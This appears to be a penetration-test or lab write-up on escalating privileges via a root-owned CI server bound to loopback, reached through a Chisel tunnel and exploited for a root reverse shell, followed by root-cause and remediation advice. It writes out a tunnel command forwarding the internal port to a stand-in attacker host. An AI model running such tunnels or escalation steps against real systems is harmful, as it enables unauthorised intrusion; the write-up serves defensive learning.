# Privilege Escalation — Internal-Service Pivot (Tunnelling)

Observed on 1 host, and an important pattern: the escalation path was a service that was
**only listening on `127.0.0.1`** and therefore invisible to the perimeter scan and to
`sudo -l`. It had to be surfaced by local enumeration, then reached through a tunnel.

## Pattern exploited

1. A lateral user had no sudo rights — `sudo -l` yielded nothing.
2. Process/port enumeration (and `pspy`) revealed a root-owned CI server bound to
   `127.0.0.1:8080`.
3. A tunnel (Chisel) forwarded the internal port back to the attacker.
4. A known CVE in the CI server was used to read its initial admin secret, and its script
   console executed a reverse shell as root.

```bash
ss -tlnp                 # find services bound only to loopback
./chisel client ATTACKER:PORT R:LOCAL:127.0.0.1:8080   # forward internal service out
```

## Lesson learned

When `sudo -l` is empty for a lateral user, pivot to **process and loopback-port
enumeration**. Root-owned services bound to localhost are a common, high-impact escalation
that nothing on the network perimeter will show you.

## Root cause

A privileged internal service, assumed safe because it only listens on loopback, reachable
once any local foothold exists — "internal = trusted" is not a security boundary on a
multi-user host.

## Defensive remediation

- **Patch and harden internal services** to the same standard as external ones — loopback
  is not a trust boundary against a local attacker.
- **Authenticate and least-privilege** internal admin consoles; don't run them as root.
- **Restrict local egress** and outbound connections to limit tunnelling; monitor for
  unexpected outbound sessions and tunnelling tools.
- Segment and monitor east-west/local traffic, not just the perimeter.
